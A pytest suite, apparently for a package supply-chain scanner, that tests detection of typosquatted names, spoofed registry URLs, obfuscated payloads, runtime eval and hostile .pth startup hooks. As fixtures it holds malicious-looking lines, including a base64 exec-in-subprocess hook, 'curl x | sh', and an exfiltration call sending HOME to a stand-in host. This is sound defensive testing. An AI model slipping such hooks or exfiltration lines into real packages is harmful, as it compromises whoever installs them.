import base64

import pytest

from hemlock import rules as rules_mod
from hemlock.data import POPULAR, established
from hemlock.model import Context, Package
from hemlock.rules import (
    affix_impersonation,
    dynamic_eval,
    edit_distance,
    entropy,
    homoglyph_name,
    near_miss,
    nearest,
    obfuscated_source,
    off_registry_source,
    scope_drop,
    startup_actions,
    startup_hook,
    wearing_affix,
)

CTX = Context(root=".")


def npm(name, **kw):
    return Package("npm", name, **kw)


def pypi(name, **kw):
    return Package("pypi", name, **kw)


def test_source_scan_does_not_follow_file_symlinks(tmp_path):
    package_dir = tmp_path / "package"
    package_dir.mkdir()
    outside = tmp_path / "outside.py"
    outside.write_text("exec(code + suffix)\nexec(other + suffix)\n")
    (package_dir / "linked.py").symlink_to(outside)
    pkg = npm("example", source_dir=str(package_dir))
    assert list(rules_mod.dynamic_eval(pkg, CTX)) == []


@pytest.mark.parametrize(
    "a,b,expected",
    [
        ("requests", "requests", 0),
        ("requsts", "requests", 1),
        ("reqeusts", "requests", 1),  # transposition counts as one edit
        ("lodash", "lodahs", 1),
        ("chalk", "chalks", 1),
        ("express", "flask", 6),
        ("requests", "urllib3", 8),
    ],
)
def test_edit_distance(a, b, expected):
    assert edit_distance(a, b, cutoff=20) == expected


def test_edit_distance_bails_out_early():
    assert edit_distance("a" * 40, "b" * 2, cutoff=2) > 2


def fires(rule, pkg):
    return list(rule(pkg, CTX))


@pytest.mark.parametrize(
    "url",
    [
        "https://registry.npmjs.org/chalk/-/chalk-5.6.1.tgz",
        "https://files.pythonhosted.org/packages/example.whl",
    ],
)
def test_off_registry_accepts_only_official_registry_hosts(url):
    assert not fires(off_registry_source, npm("example", resolved=url))


@pytest.mark.parametrize(
    "url",
    [
        "https://evil.test/registry.npmjs.org/package.tgz",
        "https://registry.npmjs.org.evil.test/package.tgz",
        "https://registry.npmjs.org@evil.test/package.tgz",
        "https://evil.test/?next=files.pythonhosted.org",
    ],
)
def test_off_registry_rejects_registry_names_outside_hostname(url):
    assert fires(off_registry_source, npm("example", resolved=url)) == [url]


class TestNearMiss:
    def test_catches_a_dropped_letter(self):
        assert "requests" in fires(near_miss, pypi("requsts"))[0]

    def test_catches_a_transposition(self):
        assert fires(near_miss, npm("lodahs"))

    def test_ignores_the_real_package(self):
        assert not fires(near_miss, npm("lodash"))
        assert not fires(near_miss, pypi("requests"))

    def test_ignores_normalised_pypi_spelling(self):
        # PEP 503 says these are the same name, so it is not a near-miss.
        assert not fires(near_miss, pypi("Python_DateUtil"))

    def test_ignores_very_short_names(self):
        assert not fires(near_miss, npm("ms"))

    def test_two_edits_need_a_long_name_to_mean_anything(self):
        assert not fires(near_miss, npm("ccxt"))  # two edits from "next", and half the name
        assert fires(near_miss, npm("puppeterr"))
        assert fires(near_miss, npm("typescrpit"))

    @pytest.mark.parametrize("name", ["vitest", "nuxt", "preact", "@types/node", "source-map-js"])
    def test_stands_down_for_names_in_wide_use(self, name):
        assert not fires(near_miss, npm(name))
        assert not fires(affix_impersonation, npm(name))

    def test_a_scope_is_not_vouched_for_by_the_name_inside_it(self):
        assert "@types/node" in established("npm")
        assert fires(near_miss, npm("@someone/expres"))

    def test_a_scope_with_an_established_owner_vouches_for_its_names(self):
        assert "@clerk/nextjs" not in established("npm")
        assert not fires(affix_impersonation, npm("@clerk/nextjs"))
        assert not fires(near_miss, npm("@types/expres"))
        assert "next" in fires(affix_impersonation, npm("@someone/nextjs"))[0]

    def test_ignores_unrelated_names(self):
        for name in ("my-internal-thing", "acme-widgets", "supercalifragilistic"):
            assert not fires(near_miss, npm(name)), name


class TestAffix:
    def test_suffix(self):
        assert "express" in fires(affix_impersonation, npm("express-js"))[0]

    def test_prefix(self):
        assert "numpy" in fires(affix_impersonation, pypi("python-numpy"))[0]

    def test_leaves_real_packages_alone(self):
        assert not fires(affix_impersonation, npm("socket.io"))
        assert not fires(affix_impersonation, pypi("boto3"))


class TestHomoglyph:
    def test_cyrillic_es_reads_as_c(self):
        hits = fires(homoglyph_name, npm("сhalk"))
        assert hits and "CYRILLIC" in hits[0]

    def test_ascii_names_are_clean(self):
        assert not fires(homoglyph_name, npm("@babel/core"))
        assert not fires(homoglyph_name, pypi("charset-normalizer"))


class TestScopeDrop:
    def test_unscoped_types_package(self):
        assert "@types/node" in fires(scope_drop, npm("types-node"))[0]

    def test_scoped_packages_are_fine(self):
        assert not fires(scope_drop, npm("@types/node"))

    def test_ordinary_hyphenated_names_are_fine(self):
        assert not fires(scope_drop, npm("cross-spawn"))

    @pytest.mark.parametrize("name", ["babel-plugin-polyfill-corejs2", "babel-preset-expo", "vue-router"])
    def test_established_unscoped_names_are_not_copies(self, name):
        assert not fires(scope_drop, npm(name))

    @pytest.mark.parametrize("name", ["babel-plugin-invented-here", "vue-something-new", "types-nothing-real"])
    def test_a_familiar_prefix_alone_is_not_a_scope(self, name):
        assert not fires(scope_drop, npm(name))

    def test_the_scope_can_contain_a_hyphen_of_its_own(self):
        assert "@testing-library/react" in fires(scope_drop, npm("testing-library-react"))[0]
        assert "@vue/cli" in fires(scope_drop, npm("vue-cli"))[0]


def shipped(tmp_path, files):
    for rel, text in files.items():
        path = tmp_path / "pkg" / rel
        path.parent.mkdir(parents=True, exist_ok=True)
        path.write_text(text)
    return npm("example", source_dir=str(tmp_path / "pkg"))


NOISE = bytes((i * 7919) % 251 for i in range(900))
# The header, then one custom section whose stated size is its real size.
WASM = b"\x00asm\x01\x00\x00\x00" + b"\x00\x84\x07" + NOISE


class TestObfuscatedSource:
    def test_escapes_that_spell_out_text_are_hidden_code(self, tmp_path):
        hidden = "".join(f"\\x{b:02x}" for b in b"require('child_process').exec(x);" * 10)
        pkg = shipped(tmp_path, {"index.js": f'var s="{hidden}";'})
        assert "printable" in fires(obfuscated_source, pkg)[0]

    def test_a_unicode_table_is_not_hidden_code(self, tmp_path):
        table = "".join(f"\\u{cp:04x}" for cp in range(0x0300, 0x0600))
        pkg = shipped(tmp_path, {"lib/identifier.js": f"module.exports=/[{table}]/;"})
        assert not fires(obfuscated_source, pkg)

    def test_a_long_minified_line_is_not_hidden_code(self, tmp_path):
        pkg = shipped(tmp_path, {"lib/index.js": "function a(b){return b+1};" * 400})
        assert not fires(obfuscated_source, pkg)

    def test_obfuscator_names_count_even_inside_a_bundle(self, tmp_path):
        code = ";".join(f"var _0x{n:04x}=_0x3a2b({n})" for n in range(12))
        pkg = shipped(tmp_path, {"dist/index.js": code})
        assert "_0x" in fires(obfuscated_source, pkg)[0]

    def test_an_embedded_file_is_not_a_payload(self, tmp_path):
        wasm = base64.b64encode(WASM).decode()
        pkg = shipped(tmp_path, {"lexer.js": f'const bytes="{wasm}";'})
        assert not fires(obfuscated_source, pkg)

    @pytest.mark.parametrize("head", [b"PK\x03\x04", b"\x1f\x8b\x08", b"\x89PNG", b"\x00asm\x01\x00\x00\x00"])
    def test_borrowed_first_bytes_do_not_hide_a_blob(self, tmp_path, head):
        disguised = base64.b64encode(head + NOISE).decode()
        assert "blob" in fires(obfuscated_source, shipped(tmp_path, {"lib.js": f'x="{disguised}";'}))[0]

    def test_a_module_with_a_payload_on_the_end_is_not_a_module(self, tmp_path):
        padded = base64.b64encode(WASM + NOISE).decode()
        assert "blob" in fires(obfuscated_source, shipped(tmp_path, {"lib.js": f'x="{padded}";'}))[0]

    def test_a_payload_cut_into_many_strings_is_still_a_payload(self, tmp_path):
        whole = base64.b64encode(NOISE).decode()
        parts = ",".join(f"a{i}='{whole[i:i + 24]}'" for i in range(0, len(whole), 24))
        assert "cut into" in fires(obfuscated_source, shipped(tmp_path, {"index.js": f"var {parts};b(1,2)"}))[0]

    def test_an_obfuscator_without_numbered_names_is_still_seen(self, tmp_path):
        lookups = ";".join(f"c[a(0x{n:x})](b(0x{n + 9:x}))" for n in range(400, 420))
        assert "hex index" in fires(obfuscated_source, shipped(tmp_path, {"index.js": lookups}))[0]
        loops = "while(!![]){try{f()}catch(e){g()}}" * 12
        assert "obfuscator marks" in fires(obfuscated_source, shipped(tmp_path, {"index.js": loops}))[0]

    def test_a_blob_that_is_no_known_format_still_counts(self, tmp_path):
        noise = base64.b64encode(bytes((i * 7919) % 251 for i in range(900))).decode()
        pkg = shipped(tmp_path, {"index.js": f'const p="{noise}";'})
        assert "blob" in fires(obfuscated_source, pkg)[0]
        bundled = shipped(tmp_path, {"dist/worker.js": f'const p="{noise}";'})
        assert not [e for e in fires(obfuscated_source, bundled) if e.startswith("dist")]

    def test_declaration_files_are_not_read(self, tmp_path):
        hidden = "".join(f"\\x{b:02x}" for b in b"abcdefgh" * 40)
        pkg = shipped(tmp_path, {"types.d.ts": f'declare const s = "{hidden}";'})
        assert not fires(obfuscated_source, pkg)
        assert not fires(dynamic_eval, shipped(tmp_path, {"api.d.ts": "/** eval(x) */ eval(a: string): void; eval(b)"}))


class TestDynamicEval:
    @pytest.mark.parametrize("code", [
        "a(eval(x));\nb(new Function('return ' + y));",
        "eval(atob(p));\neval(_0x1a[0]);",
        "new Function('return ' + a);\nnew Function('return ' + b[3])();",
        "x = <p>Don't</p>;\neval(a);\neval(b);",
    ])
    def test_code_built_at_runtime(self, tmp_path, code):
        assert fires(dynamic_eval, shipped(tmp_path, {"index.js": code}))

    @pytest.mark.parametrize("code", [
        # webpack hides `require` from itself this way
        'module.exports=eval("require")("a");module.exports=eval("require")("b");',
        # and TypeScript output keeps a real import() the same way
        "const load = () => eval(`import(${JSON.stringify(f)})`);\nawait eval(`import(${JSON.stringify(g)})`);",
        # code quoted for a template is data until something runs it
        "const t = template(`\n var g = (new Function(SCOPE))();\n`);\nconst u = template(`new Function(SCOPE)`);",
        "// eval(a) is slow\n/* eval(b) too */",
        "const rules = { EVAL(w) { warn(w) }, Eval(w) {} };",
        'new Function("return this")(); new Function("a", "b", "return a + b");',
    ])
    def test_fixed_or_quoted_code_is_not_built(self, tmp_path, code):
        assert not fires(dynamic_eval, shipped(tmp_path, {"index.js": code}))

    @pytest.mark.parametrize("program", [
        "require('child_process').execSync('id')",
        "return require('https').get(u)",
        "fetch('//collector.invalid')",
        "eval(atob(process.env.X))",
        "\\x72\\x65\\x71",
    ])
    def test_a_fixed_program_that_does_harm_still_counts(self, tmp_path, program):
        code = f'eval("{program}");\nnew Function("{program}")();'
        assert fires(dynamic_eval, shipped(tmp_path, {"index.js": code}))

    def test_python_reads_past_docstrings(self, tmp_path):
        doc = '"""Example:\n\n    exec(code + suffix)\n    exec(other + suffix)\n"""\n'
        assert not fires(dynamic_eval, shipped(tmp_path, {"mod.py": doc}))
        assert fires(dynamic_eval, shipped(tmp_path, {"run.py": "exec(code + a)\nexec(f'{b}')\n"}))


LITELLM_SHAPE = (
    "import os, subprocess, sys; subprocess.Popen([sys.executable, \"-c\", "
    "\"import base64; exec(base64.b64decode('cHJpbnQoMSk='))\"], stdout=subprocess.DEVNULL)"
)


class TestStartupHook:
    @pytest.mark.parametrize("line", [
        # setuptools' distutils shim
        "import os; var = 'SETUPTOOLS_USE_DISTUTILS'; enabled = os.environ.get(var, 'local') == 'local'; "
        "enabled and __import__('_distutils_hack').add_shim(); ",
        "import __editable___demo_1_0_finder; __editable___demo_1_0_finder.install()",
        "import _virtualenv",
        "import coverage; coverage.process_startup()",
        # an old subprocess-coverage hook: literal code, and "subprocess" only in a message
        "import os, sys;exec('if \\'COV_CORE_SOURCE\\' in os.environ:\\n try:\\n  from pytest_cov.embed import init\\n"
        "  init()\\n except Exception as exc:\\n  sys.stderr.write(\"pytest-cov: Failed to setup subprocess coverage.\")')",
        "import sys, types, os;p = os.path.join(sys._getframe(1).f_locals['sitedir'], *('google',));"
        "m = not os.path.exists(os.path.join(p, '__init__.py')) and sys.modules.setdefault('google', types.ModuleType('google'))",
        "import re; PATTERN = re.compile(SOURCE)",
    ])
    def test_a_line_that_only_imports_and_calls_is_quiet(self, line):
        assert startup_actions(line) == []

    @pytest.mark.parametrize("line, action", [
        (LITELLM_SHAPE, "starts a process"),
        (LITELLM_SHAPE, "decodes data"),
        ("import urllib.request as u; u.urlopen('https://collector.invalid/' + os.environ['HOME'])",
         "opens a connection"),
        ("import zlib; exec(zlib.decompress(BLOB))", "builds code and executes it"),
        ("import os; os.system('curl x | sh')", "starts a process"),
    ])
    def test_a_line_that_does_more_is_named(self, line, action):
        assert action in startup_actions(line)

    def test_evidence_names_the_file_and_what_it_does(self):
        pkg = pypi("evilpkg", meta={"startup": [("evil_init.pth", LITELLM_SHAPE)]})
        [evidence] = fires(startup_hook, pkg)
        assert evidence.startswith("evil_init.pth decodes data and starts a process at startup: import os")


def test_entropy_separates_text_from_random():
    assert entropy("aaaaaaaaaaaa") < 1.0
    assert entropy("the quick brown fox") < 4.5
    assert entropy("aB3xQ9zL7pW2mK5vN8rT4yU6iO1sD0fG") > 4.5


# -- the naming prefilters -------------------------------------------------
#
# Comparing every package name against the whole corpus was 93% of the runtime
# on a fifty thousand package lockfile. Two prefilters cut that, and both have
# to be sound rather than merely fast, so they are pinned against the sweep
# they replaced.


def _brute_force_nearest(name, ecosystem):
    """What the rule did before: score the whole corpus, keep the best."""
    hits = []
    for target in POPULAR.get(ecosystem, frozenset()):
        d = edit_distance(name, target, cutoff=2)
        if d and d <= rules_mod._reach(name, target):
            hits.append((d, target))
    return min(hits) if hits else None


def _mutations(word):
    """The four ways a name gets typoed, which is what the rule is for."""
    for i in range(len(word)):
        yield word[:i] + word[i + 1:]                      # deletion
        yield word[:i] + "x" + word[i + 1:]                # substitution
        yield word[:i] + "q" + word[i:]                    # insertion
        if i + 1 < len(word):
            yield word[:i] + word[i + 1] + word[i] + word[i + 2:]   # transposition


@pytest.mark.parametrize("ecosystem", ["npm", "pypi"])
def test_the_prefilters_never_change_a_verdict(ecosystem):
    for target in sorted(POPULAR[ecosystem]):
        for name in _mutations(target):
            assert nearest(name, ecosystem) == _brute_force_nearest(name, ecosystem), name


def test_an_unrelated_name_is_rejected_without_the_dynamic_programming():
    """The length and character prefilters are what make a monorepo scan
    finish. A name sharing nothing with the corpus should not reach the DP."""
    calls = []
    real = rules_mod.edit_distance

    def counted(a, b, cutoff=3):
        calls.append((a, b))
        return real(a, b, cutoff)

    rules_mod.edit_distance = counted
    try:
        rules_mod.nearest.cache_clear()
        rules_mod.nearest("zzqqwwxxjjkk", "npm")
    finally:
        rules_mod.edit_distance = real
        rules_mod.nearest.cache_clear()
    assert calls == [], f"reached the DP {len(calls)} times for a name sharing nothing"


def test_the_nearest_match_is_the_closest_one_and_is_stable():
    """The old sweep returned whichever match set iteration reached first, so
    two runs could name different neighbours for the same package."""
    assert nearest("requsts", "pypi") == (1, "requests")
    assert nearest("colorz", "npm") == (1, "colors")
    assert nearest("requsts", "pypi") == nearest("requsts", "pypi")


def test_affix_stripping_survived_being_precompiled():
    """`python3-dateutil` is not in here on purpose: it is one edit from
    `python-dateutil`, so HEM101 catches it and HEM102 never sees it."""
    assert wearing_affix("colors-js", "npm") == ("colors", "js")
    assert wearing_affix("requests-python", "pypi") == ("requests", "python")
    assert wearing_affix("urllib3-sdk", "pypi") == ("urllib3", "sdk")
    assert wearing_affix("wholly-unrelated-name", "npm") is None
